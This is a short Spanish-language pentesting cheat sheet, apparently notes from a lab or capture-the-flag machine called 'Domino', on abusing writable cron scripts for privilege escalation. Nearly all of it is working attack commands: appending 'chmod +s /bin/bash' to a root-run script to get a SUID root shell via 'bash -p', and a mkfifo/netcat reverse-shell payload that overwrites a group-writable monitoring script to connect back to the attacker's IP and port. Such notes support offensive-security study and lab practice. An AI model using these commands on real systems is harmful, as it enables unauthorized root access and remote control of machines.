# Cron — abuso de tareas programadas

Scripts de cron escribibles: shell SUID y payload de reverse shell.

## 3. Shell SUID en bash

```
echo "chmod +s /bin/bash" >> /opt/backup.sh
chmod +x /opt/backup.sh
```

Esperar a que el cron ejecute el script y comprobar:

```
ls -l /bin/bash
/bin/bash -p
```

- `-p` → mantiene los privilegios efectivos aunque el binario sea SUID.

## 4. Cron writable (script escribible)

Si el script del cron es **writable por nuestro grupo** (en **Domino**: `-rwxrwxr-- root devops`), sobrescribirlo directamente con el payload y esperar a la siguiente ejecución:

```
# payload en /opt/monitoring/health_report.sh
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc <IP_LOCAL> <PUERTO> >/tmp/f
```

Comprobar permisos antes de tocar nada:

```
ls -la /opt/monitoring/health_report.sh
```
